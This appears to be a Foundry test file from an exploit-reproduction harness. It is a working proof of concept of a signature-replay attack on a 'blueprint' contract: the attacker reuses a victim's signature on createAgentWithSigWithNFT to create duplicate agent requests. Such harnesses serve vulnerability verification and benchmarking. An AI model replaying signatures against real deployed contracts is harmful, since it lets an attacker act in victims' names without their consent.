// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "forge-std/Test.sol";

contract Exploit_105_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _victim(vm.addr(0xA11CE));
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        nft.mint(signer, 0);

        bytes32 pid = keccak256("replay-tokenid-zero-project");
        string memory proposal = "base64-proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        bytes32 firstReq = blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), url, sig, 0);
        assertTrue(firstReq != bytes32(0), "first signed call failed");

        vm.prank(attacker);
        bytes32 replayReq = blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), url, sig, 0);
        assertTrue(replayReq != bytes32(0), "replay did not create duplicate agent request");
    }
}
